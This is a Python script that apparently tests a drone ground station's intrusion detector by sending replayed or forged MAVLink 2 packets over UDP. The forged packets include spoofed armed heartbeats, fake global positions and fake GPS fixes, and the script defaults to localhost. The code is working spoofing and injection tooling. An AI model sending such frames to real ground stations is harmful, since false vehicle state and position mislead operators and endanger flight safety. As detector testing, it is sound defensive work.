#!/usr/bin/env python3
"""Send replayed or forged MAVLink 2 frames to a local ground station to test its detector.

For use only against ground stations you own, such as the MAVSentinel lab setup.
"""

import argparse
import socket
import struct
import time
from pathlib import Path

MAGIC = 0xFD
MSG_HEARTBEAT = 0
MSG_GPS_RAW_INT = 24
MSG_GLOBAL_POSITION_INT = 33
MSG_COMMAND_INT = 75
MSG_COMMAND_LONG = 76
CRC_EXTRA = {
    MSG_HEARTBEAT: 50,
    MSG_GPS_RAW_INT: 24,
    MSG_GLOBAL_POSITION_INT: 104,
    MSG_COMMAND_INT: 158,
    MSG_COMMAND_LONG: 152,
}
MODE_FLAG_ARMED = 0x80
DEFAULT_PCAP = Path(__file__).resolve().parent.parent / "tests" / "data" / "sih_idle.pcap"


def crc_accumulate(byte: int, crc: int) -> int:
    tmp = (byte ^ (crc & 0xFF)) & 0xFF
    tmp = (tmp ^ (tmp << 4)) & 0xFF
    return ((crc >> 8) ^ (tmp << 8) ^ (tmp << 3) ^ (tmp >> 4)) & 0xFFFF


def build_frame(seq: int, sysid: int, compid: int, msgid: int, payload: bytes) -> bytes:
    body = bytes([len(payload), 0, 0, seq & 0xFF, sysid, compid])
    body += msgid.to_bytes(3, "little") + payload
    crc = 0xFFFF
    for byte in body:
        crc = crc_accumulate(byte, crc)
    crc = crc_accumulate(CRC_EXTRA[msgid], crc)
    return bytes([MAGIC]) + body + struct.pack("<H", crc)


def fake_heartbeat() -> bytes:
    return struct.pack("<IBBBBB", 0, 2, 12, MODE_FLAG_ARMED, 4, 3)


def fake_position(time_boot_ms: int) -> bytes:
    lat = int(47.398643 * 1e7)
    lon = int(8.545594 * 1e7)
    alt_mm = 1_000_000
    return struct.pack("<IiiiihhhH", time_boot_ms, lat, lon, alt_mm, 0, 0, 0, 0, 0)


def read_pcap_payloads(path: Path) -> list[bytes]:
    data = path.read_bytes()
    (magic,) = struct.unpack_from("<I", data, 0)
    if magic != 0xA1B2C3D4:
        raise SystemExit(f"{path}: not a little-endian microsecond pcap")

    payloads = []
    offset = 24
    while offset + 16 <= len(data):
        _, _, captured, _ = struct.unpack_from("<IIII", data, offset)
        offset += 16
        packet = data[offset : offset + captured]
        offset += captured
        if len(packet) < 34 or packet[12:14] != b"\x08\x00":
            continue
        ip_header_size = (packet[14] & 0x0F) * 4
        udp = packet[14 + ip_header_size :]
        if len(udp) < 8:
            continue
        (udp_length,) = struct.unpack_from(">H", udp, 4)
        payloads.append(udp[8:udp_length])
    return payloads


def forged_frames(sysid: int, count: int) -> list[bytes]:
    frames = []
    for i in range(count):
        seq = 200 + i
        if i % 2 == 0:
            frames.append(build_frame(seq, sysid, 1, MSG_HEARTBEAT, fake_heartbeat()))
        else:
            payload = fake_position(time_boot_ms=i * 50)
            frames.append(build_frame(seq, sysid, 1, MSG_GLOBAL_POSITION_INT, payload))
    return frames


def fake_raw_gps(time_usec: int) -> bytes:
    lat = int(47.398193 * 1e7)
    lon = int(8.545594 * 1e7)
    return struct.pack("<QiiiHHHHBB", time_usec, lat, lon, 489_400, 70, 110, 0, 0, 3, 10)


def forged_raw_gps_frames(count: int) -> list[bytes]:
    return [
        build_frame(200 + i, 1, 1, MSG_GPS_RAW_INT, fake_raw_gps(time_usec=i * 200_000))
        for i in range(count)
    ]

def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("mode", choices=["replay", "spoof", "impostor", "gps"])
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=14550)
    parser.add_argument("--count", type=int, default=100)
    parser.add_argument("--rate", type=float, default=20.0, help="frames per second")
    parser.add_argument("--pcap", type=Path, default=DEFAULT_PCAP)
    args = parser.parse_args()

    if args.mode == "replay":
        frames = read_pcap_payloads(args.pcap)[: args.count]
    elif args.mode == "spoof":
        frames = forged_frames(sysid=1, count=args.count)
    elif args.mode == "gps":
        frames = forged_raw_gps_frames(count=args.count)
    else:
        frames = forged_frames(sysid=2, count=args.count)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"{args.mode}: sending {len(frames)} frames to {args.host}:{args.port} at {args.rate}/s")
    for frame in frames:
        sock.sendto(frame, (args.host, args.port))
        time.sleep(1.0 / args.rate)
    print("done")


if __name__ == "__main__":
    main()
